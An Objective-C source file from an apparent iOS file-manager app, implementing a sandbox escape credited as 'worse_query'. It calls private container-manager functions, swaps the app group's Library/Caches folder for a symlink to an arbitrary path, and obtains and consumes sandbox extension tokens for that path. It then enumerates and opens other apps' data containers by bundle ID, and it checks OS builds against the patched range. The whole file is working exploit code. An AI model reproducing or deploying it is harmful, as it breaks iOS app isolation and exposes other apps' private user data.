//
//  SandboxEscape.m — GT Files
//
//  worse_query by Taj C (forcequit), https://github.com/forcequitOS/worse_query
//  hotd0g by Simon Münch (lostfnm), https://github.com/lostfnm/hotd0g
//  Adapted from WQ Files (kolbicz/WQFiles) under GPL-3.0-or-later.
//

#import "SandboxEscape.h"
#import <dlfcn.h>
#import <dirent.h>
#import <errno.h>
#import <fcntl.h>
#import <string.h>
#import <sys/stat.h>
#import <sys/sysctl.h>
#import <unistd.h>
#import <xpc/xpc.h>

#pragma mark - Helpers

static NSString *GTErrno(int err) {
    return [NSString stringWithFormat:@"%s (errno %d)", strerror(err), err];
}

static BOOL GTIsDir(NSString *path) {
    struct stat st;
    return path.length && lstat(path.fileSystemRepresentation, &st) == 0 && S_ISDIR(st.st_mode);
}

static int GTOpenDirNoLinks(NSString *path) {
    const char *p = path.fileSystemRepresentation;
    if (!p) return -1;
    struct stat st;
    if (lstat(p, &st) != 0 || !S_ISDIR(st.st_mode)) return -1;
    return open(p, O_RDONLY | O_DIRECTORY | O_CLOEXEC);
}

#pragma mark - App Group

typedef struct __SecTask *SecTaskRef;
extern SecTaskRef SecTaskCreateFromSelf(CFAllocatorRef allocator);
extern CFTypeRef SecTaskCopyValueForEntitlement(SecTaskRef task, CFStringRef entitlement, CFErrorRef *error);

static NSString *GTAppGroupIdentifier(void) {
    SecTaskRef task = SecTaskCreateFromSelf(kCFAllocatorDefault);
    if (!task) return nil;
    CFTypeRef value = SecTaskCopyValueForEntitlement(task, CFSTR("com.apple.security.application-groups"), NULL);
    CFRelease(task);
    if (!value) return nil;
    NSArray *groups = (__bridge_transfer NSArray *)value;
    for (id g in groups) {
        if ([g isKindOfClass:NSString.class]) return g;
    }
    return nil;
}

static NSString *GTAppGroupPath(void) {
    NSString *group = GTAppGroupIdentifier();
    if (!group) return nil;
    NSURL *url = [NSFileManager.defaultManager containerURLForSecurityApplicationGroupIdentifier:group];
    return url.path;
}

#pragma mark - worse_query

// ── container manager API ──────────────────────────────────────────────

typedef void *(*cq_create_fn)(void);
typedef void (*cq_set_u64_fn)(void *, uint64_t);
typedef void (*cq_set_ids_fn)(void *, xpc_object_t);
typedef void *(*cq_result_fn)(void *);
typedef void (*cq_free_fn)(void *);
typedef char *(*cq_token_fn)(void *);
typedef int64_t (*ext_consume_fn)(const char *);
typedef int (*ext_release_fn)(int64_t);
typedef const char *(*co_get_path_fn)(void *);

static void *gCMgr;
static cq_create_fn  _cq_create;
static cq_set_u64_fn _cq_setClass, _cq_setFlags, _cq_setPart;
static cq_set_ids_fn _cq_setGroups;
static cq_result_fn  _cq_singleResult;
static cq_free_fn    _cq_free;
static cq_token_fn   _cq_copyToken;
static ext_consume_fn _extConsume;
static ext_release_fn _extRelease;
static co_get_path_fn _co_getPath;

static BOOL GTInitContainerMgr(void) {
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        gCMgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
        if (!gCMgr) return;
        _cq_create       = (cq_create_fn)dlsym(gCMgr, "container_query_create");
        _cq_setClass     = (cq_set_u64_fn)dlsym(gCMgr, "container_query_set_class");
        _cq_setGroups    = (cq_set_ids_fn)dlsym(gCMgr, "container_query_set_group_identifiers");
        _cq_setFlags     = (cq_set_u64_fn)dlsym(gCMgr, "container_query_operation_set_flags");
        _cq_setPart      = (cq_set_u64_fn)dlsym(gCMgr, "container_query_operation_set_part");
        _cq_singleResult = (cq_result_fn)dlsym(gCMgr, "container_query_get_single_result");
        _cq_free         = (cq_free_fn)dlsym(gCMgr, "container_query_free");
        _cq_copyToken    = (cq_token_fn)dlsym(gCMgr, "container_copy_sandbox_token");
        _co_getPath      = (co_get_path_fn)dlsym(gCMgr, "container_object_get_path");
        _extConsume      = (ext_consume_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
        _extRelease      = (ext_release_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_release");
    });
    return gCMgr && _cq_create && _cq_setClass && _cq_setGroups && _cq_setFlags
        && _cq_setPart && _cq_singleResult && _cq_free && _cq_copyToken && _extConsume;
}

// ── cache swap markers ─────────────────────────────────────────────────

static NSString *const kCacheMarker = @".gt-cache-swap";
static NSString *const kCacheSaved  = @".gt-caches-saved";

// Remove "Caches" if it's a symlink; rename saved back.
static BOOL GTRecoverCacheSwap(int libraryFD) {
    struct stat st;
    if (fstatat(libraryFD, kCacheMarker.UTF8String, &st, AT_SYMLINK_NOFOLLOW) != 0) return YES; // nothing to recover
    // Remove the symlink "Caches"
    unlinkat(libraryFD, "Caches", 0);
    // Rename saved back to Caches
    if (fstatat(libraryFD, kCacheSaved.UTF8String, &st, AT_SYMLINK_NOFOLLOW) == 0) {
        if (renameat(libraryFD, kCacheSaved.UTF8String, libraryFD, "Caches") != 0) return NO;
    }
    unlinkat(libraryFD, kCacheMarker.UTF8String, 0);
    return YES;
}

// Swap: save Caches → marker → symlink
static BOOL GTSwapCache(int libraryFD, NSString *target) {
    struct stat st;
    if (fstatat(libraryFD, "Caches", &st, AT_SYMLINK_NOFOLLOW) != 0) {
        // No Caches yet; create an empty one so we can swap it
        if (mkdirat(libraryFD, "Caches", 0755) != 0) return NO;
    }
    // Create marker
    int mfd = openat(libraryFD, kCacheMarker.UTF8String, O_WRONLY | O_CREAT | O_EXCL, 0600);
    if (mfd >= 0) close(mfd);
    // Rename Caches → saved
    if (renameat(libraryFD, "Caches", libraryFD, kCacheSaved.UTF8String) != 0) return NO;
    // Create symlink Caches → target
    if (symlinkat(target.UTF8String, libraryFD, "Caches") != 0) return NO;
    return YES;
}

// ── token management ───────────────────────────────────────────────────

static NSMutableDictionary<NSString *, NSNumber *> *gTokenCache;
static NSMutableArray<NSString *> *gTokenOrder;
static NSLock *gTokenLock;
static const NSUInteger kMaxTokens = 192;

static void GTInitTokenCache(void) {
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        gTokenCache = [NSMutableDictionary new];
        gTokenOrder = [NSMutableArray new];
        gTokenLock  = [NSLock new];
    });
}

static int64_t GTQueryToken(NSString *group, BOOL altFlags, NSString *target) {
    if (!GTInitContainerMgr()) return -2;

    // Prepare the App Group's Library
    NSString *groupPath = GTAppGroupPath();
    if (!groupPath) return -1;
    NSString *libraryPath = [groupPath stringByAppendingPathComponent:@"Library"];
    [NSFileManager.defaultManager createDirectoryAtPath:libraryPath withIntermediateDirectories:YES attributes:nil error:nil];

    int libraryFD = GTOpenDirNoLinks(libraryPath);
    if (libraryFD < 0) return -4;

    // Recover any leftover swap
    GTRecoverCacheSwap(libraryFD);

    // Swap Caches → symlink
    if (!GTSwapCache(libraryFD, target)) {
        close(libraryFD);
        return -4;
    }

    // Query the container manager
    void *query = _cq_create();
    if (!query) { GTRecoverCacheSwap(libraryFD); close(libraryFD); return -3; }

    char *token = NULL;
    @try {
        _cq_setClass(query, 7);  // app group container
        xpc_object_t ident = xpc_string_create(group.UTF8String);
        _cq_setGroups(query, ident);
        _cq_setPart(query, 3);   // Library/Caches
        _cq_setFlags(query, altFlags ? 0x0000000800000000ULL : 0x0000008000000000ULL);
        void *result = _cq_singleResult(query);
        token = result ? _cq_copyToken(result) : NULL;
    } @finally {
        _cq_free(query);
    }

    // Restore the cache swap
    GTRecoverCacheSwap(libraryFD);
    close(libraryFD);

    if (!token) return -5;

    int64_t handle = _extConsume(token);
    free(token);
    return handle >= 0 ? handle : -7;
}

static BOOL GTWorseQueryPathOpenable(NSString *path) {
    int fd = open(path.fileSystemRepresentation, O_RDONLY | O_NOFOLLOW | O_NONBLOCK | O_CLOEXEC);
    if (fd >= 0) { close(fd); return YES; }
    return errno != EPERM;
}

static BOOL GTWorseQueryGrant(NSString *path) {
    GTInitTokenCache();

    NSString *key = path.stringByStandardizingPath;
    if ([key hasPrefix:@"/var/"]) key = [@"/private" stringByAppendingString:key];

    [gTokenLock lock];
    NSNumber *known = gTokenCache[key];
    if (known) {
        [gTokenOrder removeObject:key];
        [gTokenOrder addObject:key];
        [gTokenLock unlock];
        return YES;
    }

    // Make room
    while (gTokenOrder.count >= kMaxTokens) {
        NSString *oldest = gTokenOrder.firstObject;
        int64_t h = gTokenCache[oldest].longLongValue;
        if (_extRelease && h >= 0) _extRelease(h);
        [gTokenCache removeObjectForKey:oldest];
        [gTokenOrder removeObjectAtIndex:0];
    }

    NSString *group = GTAppGroupIdentifier();
    if (!group) { [gTokenLock unlock]; return NO; }

    // Try both flag sets
    int64_t handle = GTQueryToken(group, NO, key);
    if (handle >= 0 && !GTWorseQueryPathOpenable(key)) {
        if (_extRelease) _extRelease(handle);
        handle = GTQueryToken(group, YES, key);
        if (handle >= 0 && !GTWorseQueryPathOpenable(key)) {
            if (_extRelease) _extRelease(handle);
            handle = -8;
        }
    }

    if (handle >= 0) {
        gTokenCache[key] = @(handle);
        [gTokenOrder addObject:key];
    }
    [gTokenLock unlock];
    return handle >= 0;
}

#pragma mark - iOS version checks

static BOOL GTWorseQuerySupportedOS(void) {
    if (NSProcessInfo.processInfo.operatingSystemVersion.majorVersion < 26) return NO;
    char build[32] = {0};
    size_t len = sizeof(build) - 1;
    if (sysctlbyname("kern.osversion", build, &len, NULL, 0) != 0) return YES;
    NSString *b = @(build);
    // Patched in 27.3 beta 2 (24C5049d) and later
    if ([b hasPrefix:@"24C"] || [b hasPrefix:@"24D"]) {
        // 24C5049d ≈ build fits the patched range; conservative
        if ([b compare:@"24C5049" options:NSNumericSearch] != NSOrderedAscending) return NO;
    }
    // 24E (27.4+) is also patched
    if ([b hasPrefix:@"24E"] || [b compare:@"24E" options:NSNumericSearch] != NSOrderedAscending) return NO;
    return YES;
}

#pragma mark - Container scanning

static NSString *GTFindContainer(NSString *bundleID) {
    NSString *parent = @"/private/var/mobile/Containers/Data/Application";
    NSArray *candidates = [NSFileManager.defaultManager contentsOfDirectoryAtPath:parent error:nil];
    if (!candidates) return nil;
    for (NSString *candidate in candidates) {
        NSString *metadata = [[parent stringByAppendingPathComponent:candidate]
                              stringByAppendingPathComponent:@".com.apple.mobile_container_manager.metadata.plist"];
        NSData *data = [NSData dataWithContentsOfFile:metadata];
        if (!data) continue;
        NSDictionary *plist = [NSPropertyListSerialization propertyListWithData:data options:0 format:nil error:nil];
        if (![plist isKindOfClass:NSDictionary.class]) continue;
        NSString *identifier = plist[@"MCMMetadataIdentifier"];
        if ([identifier isKindOfClass:NSString.class] && [identifier isEqualToString:bundleID]) {
            NSString *container = [parent stringByAppendingPathComponent:candidate];
            // Verify Documents exists
            NSString *docs = [container stringByAppendingPathComponent:@"Documents"];
            if ([NSFileManager.defaultManager fileExistsAtPath:docs]) return container;
        }
    }
    return nil;
}

#pragma mark - SandboxEscape

@implementation SandboxEscape {
    NSString *_group;
    BOOL _checked;
}

+ (instancetype)shared {
    static SandboxEscape *instance;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ instance = [SandboxEscape new]; });
    return instance;
}

- (instancetype)init {
    if (self = [super init]) {
        _group = GTAppGroupIdentifier();
        _checked = YES;
    }
    return self;
}

- (BOOL)available {
    return GTAppGroupIdentifier() != nil && GTWorseQuerySupportedOS();
}

- (NSString *)statusDescription {
    NSString *group = GTAppGroupIdentifier();
    if (!group) return @"缺少 App Group 授权，请使用支持 entitlements 的签名工具重新签名";
    if (!GTWorseQuerySupportedOS()) return @"当前系统版本不支持 worse_query";
    return @"沙箱逃逸已就绪 · worse_query";
}

- (NSString *)route {
    if (!GTAppGroupIdentifier()) return @"none";
    if (GTWorseQuerySupportedOS()) return @"worse_query";
    return @"none";
}

- (NSString *)findContainerForBundleID:(NSString *)bundleID {
    // First grant access to the container parent so we can list it
    NSString *parent = @"/private/var/mobile/Containers/Data/Application";
    [self grantAccess:parent];

    NSString *container = GTFindContainer(bundleID);
    if (!container) return nil;
    // Grant access to the container itself
    if (![self grantAccess:container]) {
        // Check if it's already accessible (TrollStore / jailbreak)
        NSString *docs = [container stringByAppendingPathComponent:@"Documents"];
        if (![NSFileManager.defaultManager fileExistsAtPath:docs]) return nil;
    }
    return container;
}

- (BOOL)grantAccess:(NSString *)path {
    // Already readable?
    if (GTIsDir(path)) return YES;
    // Try worse_query
    if (GTWorseQuerySupportedOS() && GTAppGroupIdentifier()) {
        return GTWorseQueryGrant(path);
    }
    return NO;
}

@end